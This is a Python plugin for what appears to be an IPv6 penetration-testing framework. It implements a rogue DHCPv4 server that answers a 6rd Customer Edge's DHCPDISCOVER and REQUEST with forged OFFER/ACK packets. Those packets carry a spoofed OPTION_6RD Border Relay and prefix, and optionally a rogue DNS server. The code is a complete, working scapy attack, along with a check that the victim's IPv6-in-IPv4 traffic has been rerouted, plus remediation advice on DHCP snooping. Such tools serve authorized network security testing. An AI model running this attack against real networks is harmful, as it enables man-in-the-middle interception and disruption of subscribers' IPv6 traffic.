"""Rogue 6rd provisioning via a forged DHCPv4 OPTION_6RD (survey 7, RFC 5969).

Root cause: a 6rd Customer Edge learns its softwire parameters - the 6rd prefix and the
Border Relay's IPv4 anycast address - over **DHCPv4**, in OPTION_6RD (option 212, RFC 5969
Sec 7.1.1). DHCPv4 on the access network is unauthenticated and first-answer-wins, so a
rogue DHCPv4 server that answers the CE's DHCPDISCOVER/REQUEST with an OFFER/ACK carrying a
forged OPTION_6RD re-homes the CE's entire IPv6 egress: with a forged **6rdBRIPv4Address**
the CE encapsulates all its IPv6-in-IPv4 (protocol 41) to the attacker's relay (a full
IPv6 man-in-the-middle for a dual-stack-via-6rd subscriber); with a forged **6rdPrefix** the
CE derives the wrong delegated prefix and its IPv6 breaks.

Distinct from ``tunnels-6rd-spoof`` (which spoofs 6rd *data-plane* packets at the relay):
here the lever is the DHCPv4 provisioning option and the prize is the CE's relay binding.

Reactive: the engine sniffs client->server DHCPv4 (UDP 67); we answer a DHCPDISCOVER with an
OFFER and a DHCPREQUEST with an ACK, both carrying the forged OPTION_6RD.
"""
from __future__ import annotations

from scapy.layers.dhcp import BOOTP, DHCP
from scapy.layers.inet import IP, UDP
from scapy.layers.l2 import Ether

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption

SERVER_PORT = 67
CLIENT_PORT = 68
BCAST_MAC = "ff:ff:ff:ff:ff:ff"
BCAST_IP = "255.255.255.255"

# DHCP message-type codes (RFC 2132): discover 1, offer 2, request 3, ack 5.
MT_DISCOVER, MT_OFFER, MT_REQUEST, MT_ACK = 1, 2, 3, 5


class SixrdProvisionSpoof(AttackPlugin):
    id = "tunnels-6rd-provision-spoof"
    name = "Rogue 6rd provisioning (DHCPv4 OPTION_6RD hijack)"
    category = "tunnels"
    aliases = ("6rd-provision-spoof", "sixrd-provision-spoof", "6rd-option-spoof")
    description = (
        "Answer a 6rd CE's DHCPv4 with a forged OPTION_6RD (opt 212, RFC 5969) so the CE "
        "builds its IPv6-in-IPv4 softwire to the attacker's Border Relay - IPv6 MITM / DoS."
    )
    survey_ref = "7"
    rfc_refs = ("RFC 5969 Sec 7.1.1", "RFC 2131", "RFC 2132")
    severity = "high"
    reactive = True
    dangerous = True
    requires_root = True
    efficacy = (
        "High where DHCP snooping is absent and the CE (re)provisions over DHCPv4 in the "
        "window; requires a 6rd CE that consumes OPTION_6RD (opt 212, RFC 5969)."
    )

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("server-ip", "attacker's DHCPv4 server IPv4 (siaddr / server-id)",
                         default="192.0.2.254"),
            PluginOption("offer", "IPv4 address to lease to the CE (yiaddr)",
                         default="192.0.2.100"),
            PluginOption("netmask", "subnet mask offered", default="255.255.255.0"),
            PluginOption("router", "default gateway offered", default="192.0.2.254"),
            PluginOption("lease", "lease time (seconds)", default=3600, type=int),
            PluginOption("sixrd-br", "rogue 6rd Border Relay IPv4(s), comma-separated "
                         "(6rdBRIPv4Address)", default="192.0.2.254"),
            PluginOption("sixrd-prefix", "6rd delegated prefix", default="2001:db8:6000::"),
            PluginOption("sixrd-prefixlen", "6rd prefix length", default=32, type=int),
            PluginOption("ipv4-masklen", "IPv4MaskLen: CE IPv4 bits shared with the 6rd prefix",
                         default=0, type=int),
            PluginOption("dns", "optional rogue DNS IPv4 server to advertise (DHCP opt 6)",
                         default=None),
        ]

    def sniff_filter(self, ctx: AttackContext) -> str:
        return f"udp and dst port {SERVER_PORT}"

    def _msgtype(self, trigger) -> int | None:
        if not trigger.haslayer(DHCP):
            return None
        for opt in trigger[DHCP].options:
            if isinstance(opt, tuple) and opt[0] == "message-type":
                return int(opt[1])
        return None

    def _sixrd(self, ctx: AttackContext) -> bytes:
        brs = [b.strip() for b in str(ctx.opt("sixrd-br", "192.0.2.254")).split(",") if b.strip()]
        return wire.sixrd_option(
            int(ctx.opt("ipv4-masklen", 0)),
            int(ctx.opt("sixrd-prefixlen", 32)),
            ctx.opt("sixrd-prefix", "2001:db8:6000::"),
            brs,
        )

    def _reply_for(self, ctx: AttackContext, trigger):
        mt = self._msgtype(trigger)
        if mt == MT_DISCOVER:
            reply_mt = MT_OFFER
        elif mt == MT_REQUEST:
            reply_mt = MT_ACK
        else:
            return None

        if not trigger.haslayer(BOOTP):
            return None
        bootp = trigger[BOOTP]
        xid = getattr(bootp, "xid", 0)
        chaddr = getattr(bootp, "chaddr", b"")
        client_mac = trigger[Ether].src if trigger.haslayer(Ether) else BCAST_MAC

        server_ip = ctx.opt("server-ip", "192.0.2.254")
        options = [
            ("message-type", reply_mt),
            ("server_id", server_ip),
            ("lease_time", int(ctx.opt("lease", 3600))),
            ("subnet_mask", ctx.opt("netmask", "255.255.255.0")),
            ("router", ctx.opt("router", "192.0.2.254")),
            (wire.OPTION_6RD, self._sixrd(ctx)),      # the forged 6rd parameters (opt 212)
        ]
        dns = ctx.opt("dns")
        if dns:
            options.append(("name_server", dns))
        options.append("end")
        return (Ether(src=ctx.src_mac, dst=client_mac)
                / IP(src=server_ip, dst=BCAST_IP)
                / UDP(sport=SERVER_PORT, dport=CLIENT_PORT)
                / BOOTP(op=2, xid=xid, yiaddr=ctx.opt("offer", "192.0.2.100"),
                        siaddr=server_ip, chaddr=chaddr)
                / DHCP(options=options))

    def respond(self, ctx: AttackContext, trigger) -> list:
        if trigger is None:
            return []
        reply = self._reply_for(ctx, trigger)
        return [reply] if reply is not None else []

    def synthetic_trigger(self, ctx: AttackContext):
        """A representative 6rd CE DHCPDISCOVER (param-req-list asks for OPTION_6RD)."""
        return (Ether(src="02:00:00:00:6d:ce", dst=BCAST_MAC)
                / IP(src="0.0.0.0", dst=BCAST_IP)
                / UDP(sport=CLIENT_PORT, dport=SERVER_PORT)
                / BOOTP(op=1, xid=0x6D6D6D6D, chaddr=b"\x02\x00\x00\x00\x6d\xce")
                / DHCP(options=[("message-type", MT_DISCOVER),
                                ("param_req_list", [212]), "end"]))

    # -------------------------------------------------- attacker-observable verification
    def verify_filter(self, ctx: AttackContext) -> str | None:
        brs = [b.strip() for b in str(ctx.opt("sixrd-br", "192.0.2.254")).split(",") if b.strip()]
        br = brs[0] if brs else "192.0.2.254"
        return f"ip proto 41 and dst host {br}"

    def verify(self, ctx: AttackContext, observed: list) -> list[dict]:
        from scapy.layers.inet import IP
        from scapy.layers.inet6 import IPv6

        hits = []
        for pkt in observed:
            try:
                if pkt.haslayer(IP) and int(pkt[IP].proto) == 41 and pkt.haslayer(IPv6):
                    outer = pkt[IP]
                    inner = pkt[IPv6]
                    hits.append((outer.src, outer.dst, inner.src, inner.dst))
            except Exception:
                continue
        if not hits:
            return []
        ces = sorted({h[0] for h in hits})
        s = hits[0]
        return [{
            "type": "sixrd-ce-hijack",
            "title": "6rd CE re-homed its IPv6 egress to the attacker's relay",
            "severity": "high", "vantage": "observable",
            "rfc": "RFC 5969 Sec 7.1.1",
            "detail": (
                f"{len(ces)} CE(s) ({', '.join(ces)}) encapsulated IPv6-in-IPv4 (proto 41) to "
                "the attacker's forged 6rd Border Relay, so their IPv6 egress is "
                "man-in-the-middled."
            ),
            "evidence": (
                f"{len(hits)} 6in4 packet(s); e.g. outer {s[0]} -> {s[1]} carrying inner "
                f"{s[2]} -> {s[3]}"
            ),
            "remediation": self.remediation(),
        }]

    def remediation(self) -> str:
        return (
            "Run DHCP snooping on the access switches so only the trusted DHCPv4 server's "
            "OFFER/ACK (UDP 67 from a server) is forwarded, and validate the OPTION_6RD "
            "Border-Relay against the provider's known 6rd relay anycast address."
        )
